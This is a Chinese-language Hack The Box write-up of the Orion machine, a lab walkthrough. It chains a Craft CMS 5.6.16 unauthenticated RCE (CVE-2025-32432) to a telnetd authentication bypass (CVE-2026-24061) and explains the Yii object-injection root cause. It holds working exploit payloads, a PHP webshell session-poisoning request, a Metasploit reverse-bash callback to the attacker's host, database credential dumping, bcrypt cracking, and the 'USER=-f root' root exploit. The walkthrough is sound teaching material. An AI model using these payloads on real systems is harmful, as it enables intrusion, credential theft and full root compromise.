---
title: HTB-Orion（Craft CMS 未授权 RCE → telnetd 认证绕过提权）
description: Hack The Box | Linux | Easy | CVE-2025-32432 | CVE-2026-24061
---
<!--more-->

## 题目考点

- Craft CMS 5.6.16 未授权 RCE（CVE-2025-32432）：Yii 对象注入（底层成因 CVE-2024-58136）+ `PhpManager` 文件包含
- `__class` 覆盖 `class` 的类型混淆（Yii 的 `createObject` 魔法键）
- `as <name>` 行为挂载语法被滥用（官方特性 → 任意类实例化）
- CSRF 与会话绑定：`CraftSessionId` + `CRAFT_CSRF_TOKEN` + `csrfTokenValue` 三者同源
- bcrypt 哈希识别与破解（cost 13，john）
- telnetd 认证绕过提权（CVE-2026-24061，`USER` 环境变量注入 `-f root`）
- 附：MSF 模块使用的三个坑（LHOST 接口选错 / payload 生命周期 / 模块源码 bug）

--------

## 一、信息收集

```bash
nmap -p- --min-rate 10000 10.129.244.146
nmap -p 22,80 -sCV 10.129.244.146
```

| 端口 | 服务 |
| --- | --- |
| 22/tcp | OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 |
| 80/tcp | nginx 1.18.0 (Ubuntu)，302 跳转 `http://orion.htb/` |

80 端口有域名跳转，写入 hosts：

```bash
echo "10.129.244.146 orion.htb" | sudo tee -a /etc/hosts
```

响应头暴露技术栈：

```
X-Powered-By: Craft CMS
Server: nginx/1.18.0 (Ubuntu)
```

站点是一家电信公司的展示页，页脚 "Powered by CraftCMS"。Craft 的控制面板固定路径是 `/admin`，`/admin` 会 302 到 `/admin/login`，**登录页页脚直接写着版本号 5.6.16**。

搜索 "craftcms 5.6.16 exploit" 命中 **CVE-2025-32432**（未授权 RCE，CVSS 10.0）。

> ### ★ 版本范围（靶机正好卡在最后一行）
>
> | 分支 | 受影响区间 | 修复版本 |
> | --- | --- | --- |
> | Craft 3.x | `3.0.0-RC1` ~ `3.9.14` | `3.9.15` |
> | Craft 4.x | `4.0.0-RC1` ~ `4.14.14` | `4.14.15` |
> | **Craft 5.x** | `5.0.0-RC1` ~ **`5.6.16`** | **`5.6.17`** ← 靶机 5.6.16 只差一个补丁级 |
> | Yii2（底层成因） | `<= 2.0.51`（2.0.50 仅部分修复） | `2.0.52` → CVE-2024-58136 |
>
> 关键点：**CVE-2025-32432 的根因在 Yii 框架侧**，所以两处修复**任一处生效即可断链**：
>
> - Craft `5.6.17` 在 transformer 上补了 `ImageTransformerInterface` 类型校验；
> - Yii `2.0.52` 给 `as ` 行为挂载分支补上了 `Behavior` 子类校验。
>
> 也就是说这台机器只要 `composer update` 任何一个依赖就可能打不通了 —— 靶机固定留在 `5.6.16` + 旧版 Yii 才能复现。

--------

## 二、漏洞原理

### 2.1 漏洞入口：匿名可达的 generate-transform

`craft\controllers\AssetsController`：

```php
protected array|bool|int $allowAnonymous = ['generate-thumb', 'generate-transform'];

public function actionGenerateTransform(?int $transformId = null): Response
{
    ...
    $assetId = $this->request->getRequiredBodyParam('assetId');
    $handle  = $this->request->getRequiredBodyParam('handle');   // ← 攻击者完全可控，且是数组
    $transform = ImageTransforms::normalizeTransform($handle);
    ...
}
```

`craft\helpers\ImageTransforms::normalizeTransform()` 只校验了 `width`/`height` 是数字，然后：

```php
if (is_array($transform)) {
    ...
    return Craft::createObject([
        'class' => ImageTransform::class,
        ...$transform,          // ← PHP 数组展开，攻击者的键直接注入 DI 配置
    ]);
}
```

### 2.2 `as <name>`：官方特性被滥用

`Craft::createObject()` 配置里 `as xxx` 这种键，是 Yii **文档化的行为（behavior）挂载语法**，由 `yii\base\Component::__set()` 处理：

```php
elseif (strncmp($name, 'as ', 3) === 0) {          // "as hack" 命中
    $name = trim(substr($name, 3));
    $this->attachBehavior($name, $value instanceof Behavior ? $value : Yii::createObject($value));
    return;
}
```

也就是说：**只要能往对象配置里塞一个 `as ` 开头的键，Yii 就会拿它的值去实例化任意类**。至此拿到"任意类 + 任意构造参数"的实例化能力。

### 2.3 `__class` 覆盖 `class`：类型混淆的命门（Yii 侧成因 = CVE-2024-58136）

这一层的根因在 **Yii 框架本身**，不在 Craft —— 它有自己的编号 **CVE-2024-58136**，而且和 CVE-2025-32432 是**同一批研究者**发现的（Orange Cyberdefense 的 Nicolas Bourras 等）。

Yii 官方在 [《Please upgrade to Yii 2.0.52》](https://www.yiiframework.com/news/709/please-upgrade-to-yii-2-0-52) 里把这段历史说得很清楚：

> We have fixed a security issue (GHSA-cjcc-p67m-7qxm) in 2.0.50 but there were additional issues so complete fix was done in 2.0.52.

即 **2.0.50 只是部分修复，完整修复落在 2.0.52**（PR #20243）；因为官方当时没正确分配编号，后来才单独出公告定为 CVE-2024-58136。

Yii 2.0.49 `BaseYii::createObject()`：

```php
if (isset($type['__class'])) {
    $class = $type['__class'];
    unset($type['__class'], $type['class']);   // ← __class 优先，且把 class 一起删掉
    return static::$container->get($class, $params, $type);
}

if (isset($type['class'])) {
    $class = $type['class'];
    ...
}
```

所以 payload 里：

- `class: craft\behaviors\FieldLayoutBehavior` 是**伪装**（一个合法的 Behavior 子类，让配置看起来人畜无害）；
- `__class: yii\rbac\PhpManager` 才是**实际实例化的类**；
- `__construct(): [{...}]` 由 `Container::build()` 消费，注入构造参数。

### 2.4 落地：`PhpManager` 的 `require`

`yii\rbac\PhpManager`（Yii 自带类）：

```php
public function init()
{
    parent::init();
    $this->itemFile = Yii::getAlias($this->itemFile);
    ...
    $this->load();
}

protected function loadFromFile($file)
{
    if (is_file($file)) {
        return require $file;      // ← RCE 汇点：把任意文件当 PHP 解析执行
    }
    return [];
}
```

完整链条：

```
POST body.handle（数组）
  └─ ...$handle 展开进 Craft::createObject 配置
      └─ 键 "as hack" → Component::__set → Yii::createObject(值)
          └─ __class 覆盖 class → new yii\rbac\PhpManager
              └─ __construct() 注入 itemFile
                  └─ init() → load() → loadFromFile() → require $itemFile   ⇒ RCE
```

--------

## 三、漏洞利用

### 3.1 取会话与 CSRF

`generate-transform` 虽是匿名可达，但 Craft 对 POST 开 CSRF，且 token 与 session 绑定，所以三样东西必须同源：

```bash
curl -s -c cookies.txt -b cookies.txt -H 'Accept: application/json' \
  http://orion.htb/actions/users/session-info -o info.json
TOKEN=$(grep -oP '"csrfTokenValue":"\K[^"]+' info.json)

# 或者从登录页抓隐藏域
curl -s -c cookies.txt http://orion.htb/admin/login -o login.html
TOKEN=$(grep -oP 'name="CRAFT_CSRF_TOKEN" value="\K[^"]+' login.html | head -1)
```

三个要素：`CraftSessionId` cookie、`CRAFT_CSRF_TOKEN` cookie、以及作为 `X-CSRF-Token` 头的 `csrfTokenValue`。

### 3.2 方法一：FnStream gadget（一个请求验证漏洞，无需落地文件）

`GuzzleHttp\Psr7\FnStream` 在**析构时**会回调 `_fn_close`，而 `_fn_close` 正好可以用属性注入随手设置 → 等价于**任意函数调用**。

```json
{
  "assetId": 81,
  "handle": {
    "width": 123, "height": 123,
    "as session": {
      "class": "craft\\behaviors\\FieldLayoutBehavior",
      "__class": "GuzzleHttp\\Psr7\\FnStream",
      "__construct()": [[]],
      "_fn_close": "phpinfo"
    }
  }
}
```

```bash
curl -s -b cookies.txt -H "X-CSRF-Token: $TOKEN" -H "Content-Type: application/json" \
  -X POST 'http://orion.htb/index.php?p=actions/assets/generate-transform' \
  -d @fn.json -o resp.html
grep -a -o 'PHP Version [0-9.]*' resp.html     # → PHP Version 8.2.30
```

看到 PHP Version 就证明 RCE 成立。`assetId` 取任意值即可——gadget 在 `normalizeTransform()` 内就已执行，而 `Asset::findOne(['id'=>$assetId])` 在它**后面**才调用（这点能省掉大量"找一个有效 assetId"的无用功）。

### 3.3 方法二：MSF 一把梭（推荐）(我用的方法)

```
msfconsole
use exploit/linux/http/craftcms_preauth_rce_cve_2025_32432
set RHOSTS orion.htb
set VHOST orion.htb
set LHOST tun0            # 解析为 10.10.16.58
set LPORT 4445
set TARGET 1              # Unix/Linux Command Shell
set PAYLOAD cmd/unix/reverse_bash
show options
run
```

成功回显：

```
[*] Started reverse TCP handler on 10.10.16.58:4445
[*] Running automatic check ("set AutoCheck false" to disable)
[*] Checking RCE: 6396+4061
[+] The target is vulnerable. Detected RCE: send 6396+4061, got 10457!
[*] Injecting stub & triggering payload...
[*] Command shell session 1 opened (10.10.16.58:4445 -> 10.129.244.146:37976)
```

> **注意 `assetId` 不用管**：模块的 `ASSET_ID` 虽然是 required，但填任意数字都行，原因同 3.2。

### 3.4 方法三（备选）：session 投毒 + PhpManager

原理与 3.2 相同，只是把"要 include 的文件"换成我们自己写入的 PHP session 文件：

```bash
# ① 投毒：把 PHP 代码通过查询参数写进 session 文件
#    原理：p=admin/dashboard 触发 loginRequired() → setReturnUrl(getUrl())
#    getUrl() 返回的是【原始未解码的 REQUEST_URI】，所以 payload 必须原样送达
curl -g -s -c poison.jar \
  'http://orion.htb/index.php?p=admin/dashboard&a=<?=system($_GET["c"]);die()?>' \
  -o /dev/null
SID=$(awk '$6=="CraftSessionId"{print $7}' poison.jar)

# ② 触发：itemFile 指向该 session 文件
cat > trigger.json <<EOF
{"assetId":81,"handle":{"width":123,"height":123,"as session":{
  "class":"craft\\behaviors\\FieldLayoutBehavior",
  "__class":"yii\\rbac\\PhpManager",
  "__construct()":[{"itemFile":"/var/lib/php/sessions/sess_$SID"}]}}}
EOF

curl -g -s -b cookies.txt -H "X-CSRF-Token: $TOKEN" -H "Content-Type: application/json" \
  -X POST "http://orion.htb/index.php?p=actions/assets/generate-transform&c=id" \
  -d @trigger.json -o out.html
grep -a 'uid=' out.html        # → uid=33(www-data) gid=33(www-data)
```

命中 `NONONO`（或服务端拒绝）时优先检查 **URL 有没有被自动编码**：`%3C?=...` 写进 session 文件后不会被当 PHP 解析。

--------

## 四、踩坑记录（本次真正的难点）

这一段比漏洞本身更值得记录。**前六轮 run 全部失败**，而且每次失败的原因都不一样。

### 4.1 坑一：LHOST 用成了 WSL 的 NAT 地址

```
   Name   Current Setting
   LHOST  172.26.114.147     ← 错
```

实测网络接口：

```
lo    UNKNOWN  127.0.0.1/8
eth0  UP       172.26.114.147/20      ← WSL 的 NAT 地址，靶机永远路由不到
tun0  UNKNOWN  10.10.16.58/23         ← HTB VPN，和 MSF 在同一网络命名空间
```

`172.26.114.147` 是 WSL2 的 NAT 内网地址。把它设成 LHOST，**靶机回连的包无处可去**，无论换什么 payload 都白搭。

**正解**：`set LHOST tun0`（让 MSF 自己解析接口当前 IP，避免硬编码过期地址），或直接写 `10.10.16.58`。

> 现象旁证：设错时会看到 `[-] Handler failed to bind to 10.10.16.58:4444:-  -`，随后 MSF 回落到 `0.0.0.0:4444`。

### 4.2 坑二：meterpreter 秒死（PHP In-Memory 的生命周期问题）

```
[*] Sending stage (72686 bytes) to 10.129.244.146
[*] 10.129.244.146 - Meterpreter session 1 closed.  Reason: Died
```

`Sending stage` 说明**回连已经成功**（否则 MSF 不会推 stage），问题在 payload 存活。

一个 PHP 反弹 shell 需要三条腿：**socket**（`fsockopen`/`stream_socket_client`）、**executor**（`proc_open`/`system`）、**escape**（`pcntl_fork` + `posix_setsid`，用来脱离请求生命周期）。而 `PHP In-Memory` target 的 payload 是**被 `eval` 进触发请求的**，不 detach —— 请求一结束、或 FPM 回收 worker、或 `max_execution_time` 到期，meterpreter 立刻跟着死。

**正解**：换 **target 1（Unix/Linux Command Shell）**。看模块的 `exploit` 方法就明白了：

```ruby
raw = target['Arch'] == ARCH_PHP ? payload.encoded : php_exec_cmd(payload.encoded)
```

target 1 会把命令包成 `system('bash -i >& /dev/tcp/...')` 执行 → **shell 是独立子进程，不随请求结束而死**。

### 4.3 坑三：Metasploit 模块自身的 Ruby 语法 bug（一字符）

按上面的思路切到 target 1 后，报错依旧：

```
[-] Exploit failed: cmd/unix/reverse_bash is not a compatible payload.
```

翻模块源码，问题在这里：

```ruby
[
  'Unix/Linux Command Shell',
  {
    'Platform' => %(unix linux),     # ← BUG
    'Arch' => ARCH_CMD
  }
],
```

`%(unix linux)` 在 Ruby 里是**字符串** `"unix linux"`（数组应写 `%w(unix linux)`）。而 MSF 的 `lib/msf/core/module/platform_list.rb`：

```ruby
def self.transform(src)
  from_a(Array.wrap(src))     # Array.wrap("unix linux") => ["unix linux"]，只剩 1 个元素
end

def supports?(platform_list)
  platform_list.platforms.each do |pl|
    ...
    platforms.each do |p|
      if p >= pl              # 假平台 "unix linux" 与真实 unix/linux 无 rank 关系
        supported = true
        break
      end
    end
    return false unless supported
  end
  true
end
```

→ target 1 的平台列表变成**一个名为 `"unix linux"` 的假平台**，任何 `cmd/*` payload 都被判定不兼容。**这不是使用者的错，是模块 bug**（master 分支当时仍未修）。

**修复（一行）**：

```ruby
'Platform' => %w(unix linux),
```

两个安装位置都要改（nightly 与 apt 布局不同）：

- `/opt/metasploit-framework/embedded/framework/modules/exploits/linux/http/craftcms_preauth_rce_cve_2025_32432.rb`（nightly 安装）
- `/usr/share/metasploit-framework/modules/exploits/linux/http/craftcms_preauth_rce_cve_2025_32432.rb`（apt 安装）

```bash
sudo sed -i "s/'Platform' => %(unix linux),/'Platform' => %w(unix linux),/" <模块文件>
ruby -c <模块文件>        # → Syntax OK
```

改完**重启 msfconsole**，用 `show payloads` 验证：能列出 `cmd/unix/*` 就说明补丁生效。

### 4.4 顺带记录

- `set LOPRT 4444` 这种拼写错误，MSF 会**静默**创建一个无关的 datastore 项并回显 `LOPRT => 4444`，很有迷惑性。改完参数一定 `show options` 复核。

- **切换 target / payload 会把 LHOST、RHOSTS、VHOST 重置**，每次 `run` 前都要重新确认。

- 交互 shell 是裸 `cmd/unix`，没有提示符美化，用
  `python3 -c 'import pty; pty.spawn("/bin/bash")'` 升级。
  
- `sessions` 的正确用法是 `sessions -l`（列表）/ `sessions -i <id>`（进入）。

  run之后并没有其他特殊回显

  我用background回到msfconsole中，用

  ```
  sessions -l
  ```

  查看会话

  再用

  ```
  session -i id
  ```

  进入shell，没有任何提示

  所以我猜测是低级shell，在终端输入whoami验证用户为www-data

  ```bash
  python3 -c 'import pty; pty.spawn("/bin/bash")'
  ```

  升级为交互式shell

--------

## 五、www-data → adam

### 5.1 读 .env 拿数据库口令

```bash
www-data@orion:~$ find / -name ".env" 2>/dev/null
/var/www/html/craft/.env
```

```ini
CRAFT_SECURITY_KEY=RRS86F6i2JQKdC6kfEI7frVxA47WVMx8
CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_DATABASE=orion
CRAFT_DB_USER=root
CRAFT_DB_PASSWORD=SuperSecureCraft123Pass!
```

### 5.2 dump users 表

```bash
www-data@orion:~$ mysql -h 127.0.0.1 -u root -p
Enter password: SuperSecureCraft123Pass!

MariaDB [orion]> select username,email,password from orion.users;
+----------+----------------+--------------------------------------------------------------+
| username | email          | password                                                     |
+----------+----------------+--------------------------------------------------------------+
| admin    | adam@orion.htb | $2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS |
+----------+----------------+--------------------------------------------------------------+
```

### 5.3 破解 bcrypt

`$2y$13$` = **bcrypt**，cost 13（2¹³ = 8192 轮迭代）。bcrypt 是自适应慢哈希，只能字典。

```bash
# kali 里 rockyou 是压缩包
zcat /usr/share/wordlists/rockyou.txt.gz | john --stdin --format=bcrypt adam.hash
john --show --format=bcrypt adam.hash
```

```
Loaded 1 password hash (bcrypt [Blowfish 32/64 X3])
Will run 32 OpenMP threads
Cost 1 (iteration count) is 8192 for all loaded hashes
darkangel        (?)
1g 0:00:00:06  0.1464g/s 126.5p/s 126.5c/s 126.5C/s evelyn..felipe
1 password hash cracked, 0 left
```

→ **`darkangel`**（6 秒命中）

> 注意 `.env` 里的 `SuperSecureCraft123Pass!` **只是数据库密码**，不是 adam 的登录密码。
> GPU 可用也可用 hashcat：`-m 3200`；WSL 里通常拿不到 GPU，会报 `ERROR: no OpenCL device`，用 john 更省事。

### 5.4 SSH 登录拿 user.txt

```bash
ssh adam@orion.htb        # 密码 darkangel
adam@orion:~$ cat user.txt
e23505e813a454db2cb7b2fa7db0418c
```

--------

## 六、adam → root

### 6.1 枚举

```bash
adam@orion:~$ sudo -l
Sorry, user adam may not run sudo on orion.

adam@orion:~$ ss -tlnp
LISTEN   0  511        0.0.0.0:80        0.0.0.0:*
LISTEN   0  128        0.0.0.0:22        0.0.0.0:*
LISTEN   0  80       127.0.0.1:3306      0.0.0.0:*
LISTEN   0  4096   127.0.0.53%lo:53      0.0.0.0:*
LISTEN   0  10       127.0.0.1:23        0.0.0.0:*      ← 只监听本地，所以前面没发现
```

**telnet 只监听 `127.0.0.1`**，从外部扫不到，必须在机器上才能看到。

```bash
adam@orion:~$ telnet --version
telnet (GNU inetutils) 2.7
```

### 6.2 telnetd 认证绕过（CVE-2026-24061）

GNU inetutils 2.7 的 telnetd 把 `USER` 环境变量**未经过滤**地传给 `login(1)`。构造 `USER='-f root'`，`login` 会把 `-f root` 当成参数解析 —— `-f` 表示"跳过认证，直接以指定用户登录"：

```bash
adam@orion:~$ USER='-f root' telnet -a 127.0.0.1 23
Trying 127.0.0.1...
Connected to 127.0.0.1.
Linux 5.15.0-177-generic (orion) (pts/2)
...
root@orion:~# id
uid=0(root) gid=0(root) groups=0(root)
root@orion:~# cat root.txt
c987eb88df17bfd3ce584af5a2a2b9ee
```

**免密直接成 root。**（`-a` 让 telnet 自动发送用户名，配合被污染的 `USER` 变量完成注入。）

--------

## 七、链路总结

```
nmap → 80 (nginx) → orion.htb
  └─ Craft CMS 5.6.16 → CVE-2025-32432（未授权 RCE）
      └─ POST /index.php?p=actions/assets/generate-transform
          └─ handle 数组展开 → as <name> 行为注入
              └─ __class 覆盖 class → yii\rbac\PhpManager
                  └─ itemFile → require() ⇒ www-data shell
                      └─ .env 泄露 DB 口令 → dump users 表
                          └─ bcrypt → john → darkangel
                              └─ ssh adam ⇒ user.txt
                                  └─ 127.0.0.1:23 telnetd (inetutils 2.7)
                                      └─ USER='-f root' ⇒ root ⇒ root.txt
```

--------

## FLAG

```plain
user.txt: e23505e813a454db2cb7b2fa7db0418c
root.txt: c987eb88df17bfd3ce584af5a2a2b9ee
```

--------

## 参考

- Craft 官方公告 GHSA-f3gw-9ww9-jmc3 — https://github.com/craftcms/cms/security/advisories/GHSA-f3gw-9ww9-jmc3
- NVD CVE-2025-32432 — https://nvd.nist.gov/vuln/detail/CVE-2025-32432
- Orange Cyberdefense 在野利用分析 — https://sensepost.com/blog/2025/investigating-an-in-the-wild-campaign-using-rce-in-craftcms/
- 0xdf 的 Orion 战报 — https://0xdf.gitlab.io/2026/07/14/htb-orion.html
- dev.to 战报（同样卡在回连） — https://dev.to/greenbladesec/htb-orion-craftcms-rce-a-reverse-shell-that-wouldnt-connect-and-a-telnetd-auth-bypass-4nj2
- Yii2 `BaseYii::createObject`（`__class` 优先于 `class` 的逻辑就在这里） — https://github.com/yiisoft/yii2/blob/2.0.49/framework/BaseYii.php
- Yii2 `yii\rbac\PhpManager`（`loadFromFile()` 里的 `require`） — https://github.com/yiisoft/yii2/blob/2.0.49/framework/rbac/PhpManager.php
- Yii 官方公告《Please upgrade to Yii 2.0.52》（CVE-2024-58136 溯源） — https://www.yiiframework.com/news/709/please-upgrade-to-yii-2-0-52
- Yii 安全公告 GHSA-cjcc-p67m-7qxm — https://github.com/advisories/GHSA-cjcc-p67m-7qxm
- Yii2 完整修复 PR #20243 — https://github.com/yiisoft/yii2/pull/20243
- Debian 安全跟踪 CVE-2024-58136 — https://security-tracker.debian.org/tracker/CVE-2024-58136
